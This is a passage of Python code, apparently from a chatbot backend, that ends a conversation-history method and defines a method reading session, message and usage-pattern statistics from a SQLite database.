                    })
            
            return history
            
        except Exception as e:
            logger.error(f"Error getting conversation history: {e}")
            return []
    
    def get_learning_stats(self) -> Dict[str, Any]:
        """Get learning statistics"""
        try:
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()
            
            # Get total conversations
            cursor.execute('SELECT COUNT(DISTINCT session_id) FROM conversations')
            total_sessions = cursor.fetchone()[0]
            
            # Get total messages
            cursor.execute('SELECT COUNT(*) FROM conversations')
            total_messages = cursor.fetchone()[0]
            
            # Get learning patterns
            cursor.execute('SELECT COUNT(*) FROM learning_data')
            total_patterns = cursor.fetchone()[0]
            
            # Get most used patterns
            cursor.execute('''
                SELECT pattern, usage_count 
                FROM learning_data 
                ORDER BY usage_count DESC 
                LIMIT 10
            ''')
            top_patterns = cursor.fetchall()
            
            conn.close()
            
            return {
                'total_sessions': total_sessions,
                'total_messages': total_messages,
                'total_patterns': total_patterns,
                'top_patterns': [{'pattern': p[0], 'count': p[1]} for p in top_patterns]
            }
            
        except Exception as e:
            logger.error(f"Error getting learning stats: {e}")
            return {}
